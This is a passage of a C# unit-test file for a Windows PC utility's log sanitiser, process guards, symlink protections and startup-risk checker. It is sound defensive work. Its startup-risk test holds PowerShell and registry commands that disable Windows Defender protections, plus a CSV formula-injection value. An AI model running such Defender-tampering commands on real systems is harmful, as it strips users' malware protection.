using System.IO;
using PCMan.Helpers;
using PCMan.Models;
using Xunit;

namespace PCMan.Tests;

public sealed class DiagnosticLogHelperTests
{
    [Theory]
    [InlineData("System", true)]
    [InlineData("svchost", true)]
    [InlineData("svchost.exe", true)]
    [InlineData("EXPLORER", true)]
    [InlineData("PCMan", true)]
    [InlineData("", true)]
    [InlineData(null, true)]
    [InlineData("chrome", false)]
    [InlineData("Discord", false)]
    public void IsProtectedProcess_EnforcesCoreProcessWhitelist(string? name, bool expectedProtected)
    {
        Assert.Equal(expectedProtected, DiagnosticLogHelper.IsProtectedProcess(name));
    }

    [Theory]
    [InlineData("PCMan_v1.25.0_Standalone_win-x64", 4242, 4242, true)]
    [InlineData("RenamedWorker", 4, 4242, true)]
    [InlineData("RenamedWorker", 0, 4242, true)]
    [InlineData("chrome", 9001, 4242, false)]
    public void IsProtectedProcess_WithPid_ProtectsSystemPidsAndSelfEvenWhenRenamed(
        string? name, int pid, int currentPid, bool expectedProtected)
    {
        Assert.Equal(expectedProtected, DiagnosticLogHelper.IsProtectedProcess(name, pid, currentPid));
    }

    [Theory]
    [InlineData("Discord", @"C:\Users\Alice\AppData\Local\Discord\Discord.exe", false, @"C:\Windows", true)]
    [InlineData("Discord.exe", @"C:\Users\Alice\AppData\Local\Discord\Discord.exe", false, @"C:\Windows", true)]
    [InlineData("chrome", @"C:\Program Files\Google\Chrome\Application\chrome.exe", false, @"C:\Windows", true)]
    [InlineData("ollama", @"C:\Users\Alice\AppData\Local\Programs\Ollama\ollama.exe", false, @"C:\Windows", false)]
    [InlineData("ollama", @"C:\Users\Alice\AppData\Local\Programs\Ollama\ollama.exe", true, @"C:\Windows", true)]
    [InlineData("svchost", @"C:\Windows\System32\svchost.exe", true, @"C:\Windows", false)]
    [InlineData("Discord", @"C:\Windows\System32\spoofed.exe", true, @"C:\Windows", false)]
    [InlineData("Discord", "C:/Windows/System32/spoofed.exe", true, @"C:\Windows", false)]
    [InlineData("Discord", @"C:\Windows\Temp\..\System32\spoofed.exe", true, @"C:\Windows", false)]
    [InlineData("Discord", @"C:\Windows\SysWOW64\spoofed.exe", true, @"C:\Windows", false)]
    [InlineData("Discord", null, true, @"C:\Windows", false)]
    [InlineData("Discord", "", true, @"C:\Windows", false)]
    [InlineData("notepad", @"C:\Windows\System32\notepad.exe", true, @"C:\Windows", false)]
    public void IsSafeBloatTarget_RespectsWhitelistAndSystem32Guard(
        string procName, string? exePath, bool includeAi, string winDir, bool expectedSafe)
    {
        Assert.Equal(expectedSafe, DiagnosticLogHelper.IsSafeBloatTarget(procName, exePath, includeAi, winDir));
    }

    [Fact]
    public void SanitizeLogText_RedactsPathsTokensSecretsAndNonLoopbackIps()
    {
        string raw = "Error at C:\\Users\\JohnDoe\\Desktop\\app.log\r\n" +
                     "llama-server --api-key sk-secret-12345 Authorization: Bearer eyJhbGciOiJIUzI1NiJ9\n" +
                     "proxy=https://alice:S3cr3tPass@203.0.113.42/v1 Kernel 6.8.0.45 Driver version 31.0.15.102\n" +
                     "password=MySecret!99 remote=203.0.113.42 local=127.0.0.1\x07";

        string sanitized = DiagnosticLogHelper.SanitizeLogText(raw);

        Assert.DoesNotContain("JohnDoe", sanitized);
        Assert.Contains(@"C:\Users\<USER>\Desktop\app.log", sanitized);
        Assert.DoesNotContain("sk-secret-12345", sanitized);
        Assert.Contains("--api-key [REDACTED]", sanitized);
        Assert.DoesNotContain("eyJhbGciOiJIUzI1NiJ9", sanitized);
        Assert.Contains("Bearer [REDACTED]", sanitized);
        Assert.DoesNotContain("alice:S3cr3tPass", sanitized);
        Assert.Contains("https://[REDACTED]@[REDACTED-IP]/v1", sanitized);
        Assert.Contains("Kernel 6.8.0.45", sanitized);
        Assert.Contains("Driver version 31.0.15.102", sanitized);
        Assert.DoesNotContain("MySecret!99", sanitized);
        Assert.Contains("password=[REDACTED]", sanitized);
        Assert.DoesNotContain("203.0.113.42", sanitized);
        Assert.Contains("[REDACTED-IP]", sanitized);
        Assert.Contains("127.0.0.1", sanitized);
        Assert.DoesNotContain("\x07", sanitized, StringComparison.Ordinal);
        Assert.DoesNotContain("\r\n", sanitized, StringComparison.Ordinal);
    }

    [Fact]
    public void BuildAiDiagnosticPrompt_FormatsHardwareAndSanitizedEvents()
    {
        var specs = new SystemSpecs(
            "Windows 11 Pro", "10.0.190.1", "64-bit", "ASUS", "ROG", "1.0",
            "Ryzen 7", "8 / 16", "32 GB", "RTX 4070",
            Array.Empty<StorageDriveSpec>(), Array.Empty<NetworkAdapterSpec>());
        var snap = new HardwareSnapshot(
            "Ryzen 7", 22.5, 61.0, 4100, 35.0, 1800,
            "RTX 4070", 12.0, 48.0, 1024, 8192, 256, 16.0, 1200,
            12.4, 32.0, 38.8, 42.0);
        var events = new[]
        {
            new SystemEventItem(new DateTime(2026, 5, 1, 14, 30, 0), "Disk", @"Failed reading C:\Users\Alice\file.bin from 198.51.100.9")
        };

        string prompt = DiagnosticLogHelper.BuildAiDiagnosticPrompt(specs, snap, events);

        Assert.Contains("OS: Windows 11 Pro (10.0.190.1, 64-bit)", prompt);
        Assert.Contains("CPU: Ryzen 7 | Load: 22.5% | Temp: 61C | Clock: 4100 MHz", prompt);
        Assert.Contains(@"C:\Users\<USER>\file.bin", prompt);
        Assert.Contains("[REDACTED-IP]", prompt);
        Assert.DoesNotContain("Alice", prompt);
        Assert.DoesNotContain("198.51.100.9", prompt);
    }

    [Fact]
    public void BuildAiDiagnosticPrompt_HandlesEmptyEvents()
    {
        var specs = new SystemSpecs("Win", "11", "x64", "M", "P", "B", "C", "8", "16", "G", Array.Empty<StorageDriveSpec>(), Array.Empty<NetworkAdapterSpec>());
        var snap = new HardwareSnapshot("C", 1, 40, 2000, 10, 0, "G", 0, 0, 0, 0, 0, 0, 0, 4, 16, 25, 0);

        string prompt = DiagnosticLogHelper.BuildAiDiagnosticPrompt(specs, snap, Array.Empty<SystemEventItem>());
        Assert.Contains("(No recent critical/error events found.)", prompt);
    }

    [Fact]
    public void ParsePowerPlans_ExtractsPlansAndActiveFlag()
    {
        const string sample = """
            Existing Power Schemes (* Active)
            -----------------------------------
            Power Scheme GUID: 381b4222-f694-41f0-9685-ff5bb260df2e  (Balanced) *
            Power Scheme GUID: 8c5e7fda-e8bf-4a96-9a85-a6e23a8c635c  (High performance)
            """;

        var plans = DiagnosticLogHelper.ParsePowerPlans(sample);

        Assert.Equal(2, plans.Count);
        Assert.Equal("Balanced", plans[0].Name);
        Assert.True(plans[0].IsActive);
        Assert.Equal("High performance", plans[1].Name);
        Assert.False(plans[1].IsActive);
    }

    [Fact]
    public void ParseLlmCommandLine_ExtractsPortThreadsCtxMlockAndApiKey()
    {
        const string cmd = @"llama-server.exe -m model.gguf --port 8081 --threads 8 --ctx-size 8192 --mlock --api-key topsecret";
        LocalLlmProcessInfo info = DiagnosticLogHelper.ParseLlmCommandLine(4242, "llama-server.exe", cmd, 4096.5);

        Assert.Equal(4242, info.Pid);
        Assert.Equal(8081, info.Port);
        Assert.True(info.HasMlockWarning);
        Assert.Contains("Port 8081", info.FlagsSummary);
        Assert.Contains("Threads: 8", info.FlagsSummary);
        Assert.Contains("Ctx: 8192", info.FlagsSummary);
        Assert.Equal("topsecret", DiagnosticLogHelper.ExtractApiKeyFromCommandLine(cmd));
    }

    [Fact]
    public void ParseSteamAndEpicManifests_ExtractExpectedGamesAndFilterRedistributables()
    {
        const string acf = """
            "AppState"
            {
                "appid"     "730"
                "name"      "Counter-Strike 2"
                "installdir" "Counter-Strike Global Offensive"
            }
            """;

        GameEntry? steam = DiagnosticLogHelper.ParseSteamAppManifest(acf, @"D:\SteamLibrary\steamapps");
        Assert.NotNull(steam);
        Assert.Equal("Counter-Strike 2", steam!.Title);
        Assert.Equal("steam://rungameid/730", steam.LaunchTarget);

        const string redist = """
            "AppState"
            {
                "appid"     "228980"
                "name"      "Steamworks Common Redistributables"
                "installdir" "Steamworks Shared"
            }
            """;
        Assert.Null(DiagnosticLogHelper.ParseSteamAppManifest(redist, @"D:\SteamLibrary\steamapps"));

        const string epicJson = """
            {
                "DisplayName": "Alan Wake 2",
                "InstallLocation": "D:\\Games\\AlanWake2",
                "LaunchExecutable": "AlanWake2.exe"
            }
            """;
        GameEntry? epic = DiagnosticLogHelper.ParseEpicManifestJson(epicJson);
        Assert.NotNull(epic);
        Assert.Equal("Alan Wake 2", epic!.Title);
        Assert.Equal("Epic Games", epic.Platform);
    }

    [Fact]
    public void FindListeningPidForPort_MatchesTcpListeningLine()
    {
        const string netstat = """
              TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       912
              TCP    127.0.0.1:8080         0.0.0.0:0              LISTENING       15420
              TCP    127.0.0.1:8080         127.0.0.1:51234        ESTABLISHED     15420
            """;

        Assert.Equal(15420, DiagnosticLogHelper.FindListeningPidForPort(netstat, 8080));
        Assert.Null(DiagnosticLogHelper.FindListeningPidForPort(netstat, 9999));
    }

    [Fact]
    public void SanitizeLogText_RedactsModernTokenPrefixesAndSingleTokenUrls()
    {
        string raw =
            $"groq=gsk_{new string('a', 20)} ant=sk-ant-{new string('b', 20)} " +
            $"git=https://ghp_{new string('c', 20)}@203.0.113.44/org/repo aq=AQ.{new string('d', 22)}";
        string sanitized = DiagnosticLogHelper.SanitizeLogText(raw);

        Assert.DoesNotContain("gsk_", sanitized);
        Assert.DoesNotContain("sk-ant-", sanitized);
        Assert.DoesNotContain("ghp_", sanitized);
        Assert.DoesNotContain("AQ.", sanitized);
        Assert.DoesNotContain("203.0.113.44", sanitized);
        Assert.Contains("[REDACTED]", sanitized);
        Assert.Contains("[REDACTED-IP]", sanitized);
    }

    [Fact]
    public void SanitizeLogText_And_CsvCell_HandleIpv6PublicPathsApiKeyEqualsAndFormulas()
    {
        Assert.Equal("eqSecret123", DiagnosticLogHelper.ExtractApiKeyFromCommandLine("llama-server --api-key=eqSecret123 --port 8080"));

        string raw =
            "llama --api-key=eqSecret123 time=10:12:45 peer=[2001:db8::1]:443 mapped=::ffff:203.0.113.9 " +
            "lo=::1 fe=fe80::1 mlo=::ffff:127.0.0.1 " +
            "pat=github_pat_1234567890abcdef1234 slack=xoxb-1234567890-abcdef " +
            @"u=C:\Users\abdelrahman\secret.txt pub=C:\Users\Public\Temp\helper.exe def=C:\Users\Default\cfg.ini";
        string cleaned = DiagnosticLogHelper.SanitizeLogText(raw);

        Assert.DoesNotContain("eqSecret123", cleaned);
        Assert.Contains("--api-key [REDACTED]", cleaned);
        Assert.Contains("10:12:45", cleaned);
        Assert.DoesNotContain("2001:db8::1", cleaned);
        Assert.DoesNotContain("203.0.113.9", cleaned);
        Assert.Contains("::1", cleaned);
        Assert.Contains("fe80::1", cleaned);
        Assert.Contains("::ffff:127.0.0.1", cleaned);
        Assert.DoesNotContain("github_pat_1234567890abcdef1234", cleaned);
        Assert.DoesNotContain("xoxb-1234567890-abcdef", cleaned);
        Assert.Contains(@"C:\Users\<USER>\secret.txt", cleaned);
        Assert.Contains(@"C:\Users\Public\Temp\helper.exe", cleaned);
        Assert.Contains(@"C:\Users\Default\cfg.ini", cleaned);
        Assert.Equal(cleaned, DiagnosticLogHelper.SanitizeLogText(cleaned));

        string csv = PCMan.Services.TelemetryRecorderService.SanitizeCsvCell("=CMD https://token@203.0.113.9");
        Assert.StartsWith("'", csv);
        Assert.DoesNotContain("203.0.113.9", csv);
        Assert.Contains("[REDACTED-IP]", csv);
    }

    [Fact]
    public void SanitizeLogText_MasksForwardSlashPathsProxyAuthLanVsPublicIpsIdempotently()
    {
        string raw =
            "Proxy-Authorization: Basic secret12345 client_secret=mysec99 C:/Users/abdelrahman/logs C:/Users/Public/ok " +
            "Basic guide lan=192.168.1.50 gw=10.0.0.1 wan=203.0.113.77 /home/<USER>/ok Token tok_998877";
        string once = DiagnosticLogHelper.SanitizeLogText(raw);
        string twice = DiagnosticLogHelper.SanitizeLogText(once);

        Assert.Equal(once, twice);
        Assert.DoesNotContain("abdelrahman", once);
        Assert.DoesNotContain("secret12345", once);
        Assert.DoesNotContain("mysec99", once);
        Assert.DoesNotContain("tok_998877", once);
        Assert.DoesNotContain("203.0.113.77", once);
        Assert.Contains("C:/Users/<USER>/logs", once);
        Assert.Contains("C:/Users/Public/ok", once);
        Assert.Contains("Proxy-Authorization: Basic [REDACTED]", once);
        Assert.Contains("Basic guide", once);
        Assert.Contains("192.168.1.50", once);
        Assert.Contains("10.0.0.1", once);
        Assert.Contains("[REDACTED-IP]", once);
    }

    [Fact]
    public void SanitizeLogText_PreservesProseWhileMaskingQuotedJsonSecretsAndProviderTokens()
    {
        var input =
            "Token bucket ok; Basic docs ready; " +
            "--password=\"qSec!\" {\"client_secret\": \"sec_12345\", \"Proxy-Authorization\": \"Basic dXNlcjpwYXNz\"} " +
            "x-goog-api-key: raw_goog_secret_1 Authorization: raw_header_token_2 " +
            "ci=ghs_serviceToken1234 pat=github_pat_1234567890abcd hf=hf_abcdef123456";

        var once = DiagnosticLogHelper.SanitizeLogText(input);
        var twice = DiagnosticLogHelper.SanitizeLogText(once);

        Assert.Equal(once, twice);
        Assert.Contains("Token bucket ok", once);
        Assert.Contains("Basic docs ready", once);
        Assert.Contains("--password=\"[REDACTED]\"", once);
        Assert.Contains("\"client_secret\": \"[REDACTED]\"", once);
        Assert.Contains("\"Proxy-Authorization\": \"Basic [REDACTED]\"", once);
        Assert.DoesNotContain("qSec!", once);
        Assert.DoesNotContain("sec_12345", once);
        Assert.DoesNotContain("dXNlcjpwYXNz", once);
        Assert.DoesNotContain("raw_goog_secret_1", once);
        Assert.DoesNotContain("raw_header_token_2", once);
        Assert.DoesNotContain("ghs_serviceToken1234", once);
        Assert.DoesNotContain("github_pat_1234567890abcd", once);
        Assert.DoesNotContain("hf_abcdef123456", once);
    }

    [Fact]
    public void SanitizeLogText_PreservesUnspecifiedIpv6MasksSecretKeyLowerBoundsAndUserDelimiters()
    {
        string raw =
            "bind=0.0.0.0 bind6=:: listen=[::]:8443 peer=198.51.100.77 " +
            "secret_key=top_skey_value sk-live-AbCdEf123456 AQ.AbCdEf123456 SG.AbCdEf123456 " +
            @"win=C:\Users\abdelrahman;next=ok nix=/home/abdelrahman/bin";
        string once = DiagnosticLogHelper.SanitizeLogText(raw);
        string twice = DiagnosticLogHelper.SanitizeLogText(once);

        Assert.Equal(once, twice);
        Assert.Contains("bind=0.0.0.0", once);
        Assert.Contains("bind6=::", once);
        Assert.Contains("listen=[::]:8443", once);
        Assert.DoesNotContain("198.51.100.77", once);
        Assert.Contains("[REDACTED-IP]", once);
        Assert.DoesNotContain("top_skey_value", once);
        Assert.DoesNotContain("sk-live-AbCdEf123456", once);
        Assert.DoesNotContain("AQ.AbCdEf123456", once);
        Assert.DoesNotContain("SG.AbCdEf123456", once);
        Assert.Contains(@"C:\Users\<USER>;next=ok", once);
        Assert.Contains("/home/<USER>/bin", once);
        Assert.DoesNotContain("abdelrahman", once);
    }

    [Fact]
    public void Cycle274_DottedIpJsonPrivacyAndNoReparseCacheCleanerGuardExternalTargets()
    {
        string rawJson = """{"log":"trace_203.0.113.55.log","oid":"1.2.3.4.5","bad":"999.999.999.999","win":"C:\\Users\\abdelrahman\\AppData","nix":"/home/abdelrahman/.cache","sg":"SG.PrefixToken123456.s4","auth":"Bearer brSecret88","cfg":"token=tokSecret77","pk":"--private-key=pkVal55"}""";
        string once = DiagnosticLogHelper.SanitizeLogText(rawJson);
        string twice = DiagnosticLogHelper.SanitizeLogText(once);
        Assert.Equal(once, twice);

        using var doc = System.Text.Json.JsonDocument.Parse(once);
        Assert.Equal("trace_[REDACTED-IP].log", doc.RootElement.GetProperty("log").GetString());
        Assert.Equal("1.2.3.4.5", doc.RootElement.GetProperty("oid").GetString());
        Assert.Equal("999.999.999.999", doc.RootElement.GetProperty("bad").GetString());
        Assert.Equal(@"C:\Users\<USER>\AppData", doc.RootElement.GetProperty("win").GetString());
        Assert.Equal("/home/<USER>/.cache", doc.RootElement.GetProperty("nix").GetString());
        Assert.Equal("[REDACTED]", doc.RootElement.GetProperty("sg").GetString());
        Assert.Equal("Bearer [REDACTED]", doc.RootElement.GetProperty("auth").GetString());
        Assert.Equal("token=[REDACTED]", doc.RootElement.GetProperty("cfg").GetString());
        Assert.Equal("--private-key=[REDACTED]", doc.RootElement.GetProperty("pk").GetString());

        Assert.Equal(11434, DiagnosticLogHelper.ParseLlmCommandLine(100, "llama-server", "--port 99999", 512).Port);

        string root = Path.Combine(Path.GetTempPath(), $"pcman_c274_{Guid.NewGuid():N}");
        string externalKeep = Path.Combine(root, "external_keep");
        string cacheRoot = Path.Combine(root, "cache");
        string subCache = Path.Combine(cacheRoot, "shader");
        string junction = Path.Combine(cacheRoot, "nested_junction");
        try
        {
            Directory.CreateDirectory(externalKeep);
            Directory.CreateDirectory(subCache);
            string keepFile = Path.Combine(externalKeep, "important.txt");
            File.WriteAllText(keepFile, "DO_NOT_DELETE");
            string junkFile = Path.Combine(subCache, "stale.bin");
            File.WriteAllText(junkFile, "junk");

            if (OperatingSystem.IsWindows())
            {
                using var p = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo
                {
                    FileName = "cmd.exe",
                    Arguments = $"/c mklink /J \"{junction}\" \"{externalKeep}\"",
                    CreateNoWindow = true,
                    UseShellExecute = false
                });
                p!.WaitForExit(5000);
                Assert.Equal(0, p.ExitCode);
            }
            else
            {
                Directory.CreateSymbolicLink(junction, externalKeep);
            }

            var (_, deletedCount) = PCMan.Services.StorageService.CleanCacheDirectories(new[] { cacheRoot });
            Assert.Equal(1, deletedCount);
            Assert.False(File.Exists(junkFile));
            Assert.True(File.Exists(keepFile));
            Assert.Equal("DO_NOT_DELETE", File.ReadAllText(keepFile));
        }
        finally
        {
            if (Directory.Exists(junction))
            {
                Directory.Delete(junction, recursive: false);
            }
            if (Directory.Exists(root))
            {
                Directory.Delete(root, recursive: true);
            }
        }
    }

    [Fact]
    public void Cycle298_ParensRedactionShortSgAndRfc1122ThisNetworkTests()
    {
        string raw = @"(C:\Users\abdelrahman\pcman.log) (/home/abdelrahman/bin) (Bearer tokSec123) (token=secret999) SG.abcdefgh.ijkl src=0.10.20.30 peer=203.0.113.5";
        string cleaned = DiagnosticLogHelper.SanitizeLogText(raw);
        Assert.Equal(cleaned, DiagnosticLogHelper.SanitizeLogText(cleaned));
        Assert.Contains(@"(C:\Users\<USER>\pcman.log)", cleaned);
        Assert.Contains("(/home/<USER>/bin)", cleaned);
        Assert.Contains("(Bearer [REDACTED])", cleaned);
        Assert.Contains("(token=[REDACTED])", cleaned);
        Assert.DoesNotContain("SG.abcdefgh.ijkl", cleaned);
        Assert.Contains("src=0.10.20.30", cleaned);
        Assert.Contains("peer=[REDACTED-IP]", cleaned);
        Assert.DoesNotContain("203.0.113.5", cleaned);
    }

    [Fact]
    public void Cycle342_ExtendedCredentialKeysAndServiceHardening_AreEnforced()
    {
        string raw = "proxy_password=pxSec11 smtp_pass=smSec22 db_password=dbSec33 x-auth-token: xaSec44 session_token=stSec55 id_token=idSec66 csrf_token=csSec77";
        string cleaned = DiagnosticLogHelper.SanitizeLogText(raw);
        Assert.Equal(cleaned, DiagnosticLogHelper.SanitizeLogText(cleaned));
        Assert.DoesNotContain("pxSec11", cleaned);
        Assert.DoesNotContain("smSec22", cleaned);
        Assert.DoesNotContain("dbSec33", cleaned);
        Assert.DoesNotContain("xaSec44", cleaned);
        Assert.DoesNotContain("stSec55", cleaned);
        Assert.DoesNotContain("idSec66", cleaned);
        Assert.DoesNotContain("csSec77", cleaned);
        Assert.Contains("proxy_password=[REDACTED]", cleaned);
        Assert.Contains("smtp_pass=[REDACTED]", cleaned);
        Assert.Contains("db_password=[REDACTED]", cleaned);
    }

    [Fact]
    public void Cycle376_RedactsNonnumericPortXsrfZoneIpv6_AndBlocksJunctionWrites()
    {
        string raw =
            "InvalidURL: nonnumeric port: 'alice:SuperPass99@198.51.100.42' " +
            "x-csrf-token: xcs11 csrftoken=dj22 X-XSRF-Token: ax33 " +
            "peer=[2001:4860:4860::8888%eth0] loop=[::1%lo]";
        string once = DiagnosticLogHelper.SanitizeLogText(raw);
        Assert.Equal(once, DiagnosticLogHelper.SanitizeLogText(once));
        Assert.DoesNotContain("alice", once);
        Assert.DoesNotContain("SuperPass99", once);
        Assert.DoesNotContain("xcs11", once);
        Assert.DoesNotContain("dj22", once);
        Assert.DoesNotContain("ax33", once);
        Assert.DoesNotContain("2001:4860:4860::8888", once);
        Assert.Contains("[REDACTED-IP]", once);
        Assert.Contains("[::1%lo]", once);

        Assert.True(DiagnosticLogHelper.HasSymlinkOrJunctionInPath("C:\\bad\ndir\\out.csv"));

        string tempDir = Path.Combine(Path.GetTempPath(), $"pcman_c376_junc_{Guid.NewGuid():N}");
        string realDir = Path.Combine(tempDir, "real_logs");
        string linkDir = Path.Combine(tempDir, "link_logs");
        Directory.CreateDirectory(realDir);
        try
        {
            if (OperatingSystem.IsWindows())
            {
                using var p = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo
                {
                    FileName = "cmd.exe",
                    Arguments = $"/c mklink /J \"{linkDir}\" \"{realDir}\"",
                    CreateNoWindow = true,
                    UseShellExecute = false
                });
                p!.WaitForExit(5000);
                Assert.Equal(0, p.ExitCode);
            }
            else
            {
                Directory.CreateSymbolicLink(linkDir, realDir);
            }

            var rec = new PCMan.Services.TelemetryRecorderService(linkDir);
            var ex = Assert.Throws<UnauthorizedAccessException>(() => rec.StartRecording());
            Assert.Contains("symlink/junction", ex.Message);
            Assert.False(rec.IsRecording);
        }
        finally
        {
            if (Directory.Exists(linkDir)) Directory.Delete(linkDir, recursive: false);
            if (Directory.Exists(tempDir)) Directory.Delete(tempDir, recursive: true);
        }
    }

    [Fact]
    public void SanitizeLogText_And_SettingsService_Cycle400_Guards()
    {
        // 1. ApiKey / Api-Key / X-XSRF-Token scrubbing + idempotency + bare IPv6 %zone
        const string raw =
            "Authorization: ApiKey Secret~Key_987654 " +
            "Proxy-Authorization: Api-Key Proxy~Secret_1234 " +
            "standalone ApiKey standalone~Key12345 " +
            "X-XSRF-Token: xsrf_abc99 " +
            "remote=2001:4860:4860::8888%eth0 mapped=::ffff:203.0.113.5%eth0 local=fe80::1%eth0";

        string once = DiagnosticLogHelper.SanitizeLogText(raw);
        string twice = DiagnosticLogHelper.SanitizeLogText(once);
        Assert.Equal(once, twice);
        Assert.DoesNotContain("Secret~Key_987654", once);
        Assert.DoesNotContain("Proxy~Secret_1234", once);
        Assert.DoesNotContain("standalone~Key12345", once);
        Assert.DoesNotContain("xsrf_abc99", once);
        Assert.DoesNotContain("2001:4860:4860::8888", once);
        Assert.DoesNotContain("203.0.113.5", once);
        Assert.DoesNotContain("[REDACTED-IP]%eth0", once);
        Assert.Contains("fe80::1%eth0", once);

        // 2. SettingsService refuses symlink/junction targets for both Save and Load
        string tempDir = Path.Combine(Path.GetTempPath(), $"pcman_c400_settings_{Guid.NewGuid():N}");
        string realDir = Path.Combine(tempDir, "real");
        string linkDir = Path.Combine(tempDir, "link");
        Directory.CreateDirectory(realDir);
        string sentinelTarget = Path.Combine(realDir, "settings.json");
        File.WriteAllText(sentinelTarget, "{\"AutoCoolThresholdCelsius\":91}");
        try
        {
            if (OperatingSystem.IsWindows())
            {
                using var p = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo
                {
                    FileName = "cmd.exe",
                    Arguments = $"/c mklink /J \"{linkDir}\" \"{realDir}\"",
                    CreateNoWindow = true,
                    UseShellExecute = false
                });
                p!.WaitForExit(5000);
                Assert.Equal(0, p.ExitCode);
            }
            else
            {
                Directory.CreateSymbolicLink(linkDir, realDir);
            }

            var svc = new PCMan.Services.SettingsService(Path.Combine(linkDir, "settings.json"));
            var loaded = svc.Load();
            Assert.NotEqual(91, loaded.AutoCoolThresholdCelsius);
            svc.Save(new PCMan.Models.AppSettings { AutoCoolThresholdCelsius = 77 });
            Assert.Contains("91", File.ReadAllText(sentinelTarget));
        }
        finally
        {
            if (Directory.Exists(linkDir)) Directory.Delete(linkDir, recursive: false);
            if (Directory.Exists(tempDir)) Directory.Delete(tempDir, recursive: true);
        }
    }

    [Fact]
    public void SanitizeLogText_ApiKeyLookahead_FailClosedSymlink_BoundedRead_And_AtomicWrite_Cycle424()
    {
        // 1. (?<!-) CLI guard & token=ApiKey lookahead preserve scheme tag and idempotence
        const string sample =
            "token=ApiKey Secret~Key_1234 " +
            "hdr=Api-Key Proxy~Secret_99 " +
            "standalone ApiKey standAlone~Key123 " +
            "--api-key cliSecret99 " +
            "note=the apikey is missing";
        string once = DiagnosticLogHelper.SanitizeLogText(sample);
        Assert.Equal(once, DiagnosticLogHelper.SanitizeLogText(once));
        Assert.DoesNotContain("Secret~Key_1234", once);
        Assert.DoesNotContain("Proxy~Secret_99", once);
        Assert.DoesNotContain("standAlone~Key123", once);
        Assert.DoesNotContain("cliSecret99", once);
        Assert.Contains("token=ApiKey [REDACTED]", once);
        Assert.Contains("--api-key [REDACTED]", once);
        Assert.Contains("the apikey is missing", once);

        // 2. Fail-closed HasSymlinkOrJunctionInPath on blank/null/control paths
        Assert.True(DiagnosticLogHelper.HasSymlinkOrJunctionInPath(null));
        Assert.True(DiagnosticLogHelper.HasSymlinkOrJunctionInPath(""));
        Assert.True(DiagnosticLogHelper.HasSymlinkOrJunctionInPath("   "));
        Assert.True(DiagnosticLogHelper.HasSymlinkOrJunctionInPath("bad\x01path.json"));

        // 3. Atomic write & bounded ReadSafeTextFile + oversized SettingsService fallback
        string tempDir = Path.Combine(Path.GetTempPath(), $"pcman_c424_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempDir);
        try
        {
            string outFile = Path.Combine(tempDir, "nested", "data.txt");
            DiagnosticLogHelper.WriteAtomicUtf8Text(outFile, "hello world");
            Assert.Equal("hello world", DiagnosticLogHelper.ReadSafeTextFile(outFile, maxBytes: 64));
            Assert.Throws<InvalidDataException>(() => DiagnosticLogHelper.ReadSafeTextFile(outFile, maxBytes: 4));

            string bigSettings = Path.Combine(tempDir, "settings_big.json");
            File.WriteAllText(bigSettings, "{\"AutoCoolThresholdCelsius\":90,\"Extra\":\"" + new string('a', 1024) + "\"}");
            Assert.Throws<InvalidDataException>(() => DiagnosticLogHelper.ReadSafeTextFile(bigSettings, maxBytes: 128));
            var svc = new PCMan.Services.SettingsService(bigSettings);
            var ok = svc.Load();
            Assert.Equal(90, ok.AutoCoolThresholdCelsius);
        }
        finally
        {
            if (Directory.Exists(tempDir)) Directory.Delete(tempDir, recursive: true);
        }
    }

    [Fact]
    public void SanitizeLogText_HyphenBearerProseCliFlags_And_StartupDefenderTamper_Cycle455()
    {
        // 1. Hyphenated Bearer nodeIDs & CLI flags redact while compound prose stays intact
        const string sample =
            "node[foo-Bearer tokNode88] " +
            "[203.0.113.55-Bearer tokSecret77] " +
            "--api-key cliSec99, " +
            "-token singleHyphen99 " +
            "non-bearer header non-bearer check-up non-secret value non-secret=keepme post-token summary";

        string once = DiagnosticLogHelper.SanitizeLogText(sample);
        string twice = DiagnosticLogHelper.SanitizeLogText(once);
        Assert.Equal(once, twice);
        Assert.DoesNotContain("tokNode88", once);
        Assert.DoesNotContain("tokSecret77", once);
        Assert.DoesNotContain("cliSec99", once);
        Assert.DoesNotContain("singleHyphen99", once);
        Assert.DoesNotContain("203.0.113.55", once);
        Assert.Contains("node[foo-Bearer [REDACTED]]", once);
        Assert.Contains("[[REDACTED-IP]-Bearer [REDACTED]]", once);
        Assert.Contains("--api-key [REDACTED],", once);
        Assert.Contains("-token [REDACTED]", once);
        Assert.Contains("non-bearer header", once);
        Assert.Contains("non-bearer check-up", once);
        Assert.Contains("non-secret value", once);
        Assert.Contains("non-secret=keepme", once);
        Assert.Contains("post-token summary", once);

        // 2. StartupService catches IOAVProtection/ArchiveScanning & Registry Defender tampering + rejects control chars in AddStartupEntry
        var (ioavRisk, ioavReason) = PCMan.Services.StartupService.EvaluateStartupRisk(
            "powershell Set-MpPreference -DisableIOAVProtection $true -DisableArchiveScanning $true");
        Assert.Equal("High", ioavRisk);
        Assert.Contains("Security defense", ioavReason);

        var (regRisk, regReason) = PCMan.Services.StartupService.EvaluateStartupRisk(
            @"reg add ""HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection"" /v DisableRealtimeMonitoring /d 1 /f");
        Assert.Equal("High", regRisk);
        Assert.Contains("Security defense", regReason);

        var svc = new PCMan.Services.StartupService();
        Assert.False(svc.AddStartupEntry("bad\rname", @"C:\Tools\ok.exe"));
        Assert.False(svc.AddStartupEntry("okname", "C:\\Tools\\bad\0.exe"));
    }

    [Fact]
    public void SanitizeLogText_QueryAmpAuthHyphen_And_StartupDeobfRegTamper_Cycle522()
    {
        // 1. URL query secret scrubbing preserves '&next=...' while redacting auth= and compound hyphenated secrets, preserving non-auth=keep
        const string sample =
            "https://example.org/cb?token=secVal99&next=dashboard&non-auth=keep&auth=RealAuth77 " +
            "app-token=HyphenTok88 helper-203.0.113.77-token=secretVal99.cmd " +
            "Bearer tokBearer99&keep=1 --api-key cliSec99&stay=1";
        string cleaned = DiagnosticLogHelper.SanitizeLogText(sample);
        Assert.DoesNotContain("secVal99", cleaned);
        Assert.DoesNotContain("RealAuth77", cleaned);
        Assert.DoesNotContain("HyphenTok88", cleaned);
        Assert.DoesNotContain("secretVal99", cleaned);
        Assert.DoesNotContain("tokBearer99", cleaned);
        Assert.DoesNotContain("cliSec99", cleaned);
        Assert.DoesNotContain("203.0.113.77", cleaned);
        Assert.Contains("token=[REDACTED]&next=dashboard&non-auth=keep&auth=[REDACTED]", cleaned);
        Assert.Contains("app-token=[REDACTED]", cleaned);
